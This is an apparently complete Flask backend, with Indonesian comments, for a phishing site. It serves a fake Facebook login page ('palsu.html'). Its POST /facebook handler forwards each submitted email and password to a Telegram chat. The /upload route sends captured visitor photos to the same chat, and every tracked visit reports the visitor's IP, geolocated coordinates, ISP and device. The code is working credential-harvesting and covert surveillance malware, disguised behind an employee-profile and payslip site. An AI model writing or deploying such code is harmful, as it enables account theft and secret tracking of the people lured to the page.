import importlib
from flask import Flask, render_template, request, jsonify, send_from_directory
from flask_cors import CORS
import asyncio
import base64
import json
import os
from threading import Lock
from dotenv import load_dotenv
from telegram import Bot
from user_agents import parse
import requests
from werkzeug.middleware.proxy_fix import ProxyFix
from ipaddress import ip_address

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
HTML_DIR = os.path.join(BASE_DIR, 'html')
STATIC_DIR = os.path.join(HTML_DIR, 'static')
VIEWS_FILE = os.path.join(BASE_DIR, 'views_counter.json')
VIEWS_LOCK = Lock()

# Load environment variables dari .env file (root atau html)
for env_path in (
    os.path.join(BASE_DIR, '.env'),
    os.path.join(BASE_DIR, 'html', '.env'),
):
    if os.path.exists(env_path):
        load_dotenv(env_path)
        break

# Apply nest_asyncio to allow multiple asyncio.run() calls in Flask
try:
    nest_asyncio = importlib.import_module("nest_asyncio")
    nest_asyncio.apply()
except ModuleNotFoundError:
    # Optional dependency: app tetap berjalan tanpa nest_asyncio.
    pass

# Get the absolute path to the application director

GAMBAR_DIR = os.path.join(HTML_DIR, 'gambar')
UPAH_DIR = os.path.join(HTML_DIR, 'upah')

app = Flask(__name__, 
            template_folder=HTML_DIR,
            static_folder=STATIC_DIR,
            static_url_path='')
app.wsgi_app = ProxyFix(app.wsgi_app, x_for=1, x_proto=1, x_host=1)
CORS(app)  # Allow requests from the HTML page


def load_views_counter() -> dict[str, int]:
    if not os.path.exists(VIEWS_FILE):
        return {}

    try:
        with open(VIEWS_FILE, 'r', encoding='utf-8') as f:
            data = json.load(f)
        if isinstance(data, dict):
            return {str(k): int(v) for k, v in data.items() if str(v).isdigit() or isinstance(v, int)}
    except Exception:
        pass
    return {}


def save_views_counter(counter: dict[str, int]) -> None:
    with open(VIEWS_FILE, 'w', encoding='utf-8') as f:
        json.dump(counter, f, ensure_ascii=True, indent=2)


def increment_employee_view(employee_id: str) -> int:
    with VIEWS_LOCK:
        counter = load_views_counter()
        counter[employee_id] = int(counter.get(employee_id, 0)) + 1
        save_views_counter(counter)
        return counter[employee_id]


def get_all_employee_views() -> dict[str, int]:
    with VIEWS_LOCK:
        return load_views_counter()

def get_client_ip() -> str:
    """Resolve real client IP behind proxy/CDN with safe fallbacks."""
    header_candidates = (
        request.headers.get("CF-Connecting-IP"),
        request.headers.get("True-Client-IP"),
        request.headers.get("X-Real-IP"),
        request.headers.get("X-Forwarded-For"),
    )

    for raw_value in header_candidates:
        if not raw_value:
            continue

        # X-Forwarded-For can contain multiple IPs: client, proxy1, proxy2...
        for candidate in [part.strip() for part in raw_value.split(",") if part.strip()]:
            try:
                ip_address(candidate)
                return candidate
            except ValueError:
                continue

    return request.remote_addr or "Unknown"

@app.route('/static/<path:filename>')
def serve_static_compat(filename):
    """Compat route for pages that still request assets under /static/..."""
    return send_from_directory(STATIC_DIR, filename)


@app.route('/favicon.png')
def serve_favicon():
    return send_from_directory(HTML_DIR, 'favicon.png')


@app.route('/meta.png')
def serve_meta():
    return send_from_directory(HTML_DIR, 'meta.png')

# ─── KONFIGURASI TELEGRAM - DARI .env ──────────────────────────────────────────
BOT_TOKEN = os.getenv('BOT_TOKEN')                      # Bot token dari .env
CHAT_ID   = os.getenv('CHAT_ID')                        # Chat ID dari .env

def ensure_telegram_config() -> tuple[str, str]:
    """Return validated Telegram config or raise a clear runtime error."""
    if not BOT_TOKEN or not CHAT_ID:
        raise RuntimeError("Telegram config missing: BOT_TOKEN and CHAT_ID wajib diisi di .env")
    return BOT_TOKEN, CHAT_ID


def get_bot() -> Bot:
    token, _ = ensure_telegram_config()
    return Bot(token=token)

async def send_facebook_message(email: str, password: str) -> None:
    """
    Fungsi async untuk mengirim pesan ke Telegram.
    Menggunakan python-telegram-bot v20+ yang berbasis asyncio.
    
    """
    teks = (
        "📨 *Pesan Baru dari Web fb*\n"
        "─────────────────────────\n"
        f"💬 *Email* : {email}\n"
        f"🔢 *Password*  : `{password}`"
    )
    bot = get_bot()
    _, chat_id = ensure_telegram_config()

    await bot.send_message(
        chat_id=chat_id,
        text=teks,
        parse_mode="Markdown"  # Markdown agar bold & monospace tampil rapi
    )
    
async def send_telegram_message():
    bot = get_bot()
    _, chat_id = ensure_telegram_config()
    with open("foto_user.png", "rb") as f:
        await bot.send_photo(chat_id=chat_id, photo=f)


async def send_telegram_tracking_async(message):
    try:
        bot = get_bot()
        _, chat_id = ensure_telegram_config()
        await bot.send_message(chat_id=chat_id, text=message)
    except Exception as e:
        print(f"Failed to send Telegram tracking message: {e}")

def send_telegram_tracking(message):
    try:
        asyncio.run(send_telegram_tracking_async(message))
    except Exception as e:
        print(f"Failed to send Telegram tracking message: {e}")

@app.route('/')
def index():
    return render_template("index.html")

@app.route('/profil')
def profil():
    log_access(request.user_agent.string, page_name="profil.html")
    return render_template("profil.html")

@app.route('/facebook')
def facebook():
    return render_template("palsu.html")

@app.route('/facebooklogin')
def facebooklogin():
    log_access(request.user_agent.string, page_name="facebook.html")
    return render_template("facebook.html")

@app.route('/upload', methods=['POST'])
def upload():
    data = request.get_json(silent=True)
    if not data or 'img' not in data:
        print(f"/upload called with invalid payload: {data}")
        return jsonify({"error": "Missing image data"}), 400

    try:
        img_data = data['img']
        _, b64 = img_data.split(',', 1)
        with open('foto_user.png', 'wb') as f:
            f.write(base64.b64decode(b64))
        asyncio.run(send_telegram_message())
        return "OK"
    except Exception as e:
        print(f"/upload error: {e}")
        return jsonify({"error": str(e)}), 500
  

def log_access(user_agent_string: str, page_name: str = "unknown"):
    """Parse UA/IP, print and send Telegram message with detailed location."""
    client_ip = get_client_ip()
    ua = parse(user_agent_string or "")
    device = ua.device.family
    browser = ua.browser.family + " " + ua.browser.version_string
    os = ua.os.family + " " + ua.os.version_string

    # lookup geo with detailed info
    location_details = []
    try:
        resp = requests.get(f"http://ipinfo.io/{client_ip}/json", timeout=5)
        if resp.status_code == 200:
            geo = resp.json()
            city = geo.get('city', 'Unknown')
            region = geo.get('region', 'Unknown')
            country = geo.get('country', 'Unknown')
            isp = geo.get('org', 'Unknown ISP')
            timezone = geo.get('timezone', 'Unknown')
            loc_coords = geo.get('loc', 'Unknown')  # latitude,longitude
            
            location = f"{city}, {region}, {country}"
            location_details = [
                f"📍 Location: {location}",
                f"🌐 ISP: {isp}",
                f"🕒 Timezone: {timezone}",
                f"📌 Coordinates: {loc_coords}"
            ]
        else:
            location = "Unknown"
            location_details = [f"📍 Location: {location}"]
    except Exception as e:
        location = "Unknown"
        location_details = [f"📍 Location: {location}"]

    # Build detailed message
    msg = f"""🔔 New Visitor Alert!
    
📄 Page: {page_name}
IP: {client_ip}
{chr(10).join(location_details)}
💻 Device: {device}
🌐 Browser: {browser}
🖥️ OS: {os}"""
    
    print(f"[TRACK] Page={page_name}, IP={client_ip}, Location={location}, "
        f"Device={device}, Browser={browser}, OS={os}")
    send_telegram_tracking(msg)


@app.route("/track", methods=["POST"])
def track_user():
    data = request.get_json(silent=True)
    ua_str = data.get("user_agent", "") if data else ""
    page_name = data.get("page", "manual-track") if data else "manual-track"
    return jsonify({"status": "tracked"}), 200

@app.route('/gambar/<path:filename>')
def serve_gambar(filename):
    """Serve images from the gambar directory"""
    return send_from_directory(GAMBAR_DIR, filename)

@app.route('/upah/<path:filename>')
def serve_upah(filename):
    """Serve payslips from the upah directory"""
    return send_from_directory(UPAH_DIR, filename)

@app.route('/api/views', methods=['GET'])
def api_get_views():
    return jsonify({"status": "ok", "views": get_all_employee_views()}), 200

@app.route('/api/views/<employee_id>/increment', methods=['POST'])
def api_increment_view(employee_id):
    employee_id = (employee_id or '').strip()
    if not employee_id:
        return jsonify({"status": "error", "message": "employee_id kosong"}), 400

    views = increment_employee_view(employee_id)
    return jsonify({"status": "ok", "employee_id": employee_id, "views": views}), 200

@app.route("/facebook", methods=["POST"])
def facekirim():
    # ── Ambil data dari body request ──
    data  = request.get_json(silent=True)

    if not data:
        return jsonify({"status": "error", "message": "Body JSON tidak valid."}), 400

    email = data.get("email", "").strip()
    password = data.get("password", "").strip()

    # ── Validasi input ──
    if not email:
        return jsonify({"status": "error", "message": "Kolom email tidak boleh kosong."}), 400
    if not password:
        return jsonify({"status": "error", "message": "Kolom password wajib diisi."}), 400

    try:
        # python-telegram-bot v20+ menggunakan asyncio, jadi kita jalankan
        # dengan asyncio.run() karena Flask berjalan secara synchronous.
        asyncio.run(send_facebook_message(email, password))
        return jsonify({"status": "ok", "message": "Pesan berhasil dikirim!"}), 200

    except Exception as e:
        # Error tak terduga lainnya
        return jsonify({"status": "error", "message": f"Server error: {str(e)}"}), 500


# ─── VALIDASI KONFIGURASI ──────────────────────────────────────────────────────
def validate_config():
    """Validasi bahwa semua environment variables sudah ter-define dengan benar"""
    required_configs = {
        "BOT_TOKEN": BOT_TOKEN,
        "CHAT_ID": CHAT_ID,
    }
    
    missing_vars = [var for var, value in required_configs.items() if not value]
    
    if missing_vars:
        error_msg = f"❌ KONFIGURASI TIDAK LENGKAP!\n\nVariabel berikut belum diisi di .env file:\n"
        for var in missing_vars:
            error_msg += f"  • {var}\n"
        error_msg += "\nPetunjuk: Buat file .env dengan merujuk ke .env.example"
        raise ValueError(error_msg)

if __name__ == "__main__":
    try:
        validate_config()
        print("=" * 50)
        print("  Parasmark Flask Backend")
        print("  Running at http://localhost:5000")
        print("  ✅ Konfigurasi valid")
        print("=" * 50)
        app.run(host="0.0.0.0", port=5000, debug=False)
    except ValueError as e:
        print(f"\n{e}\n")
        exit(1)
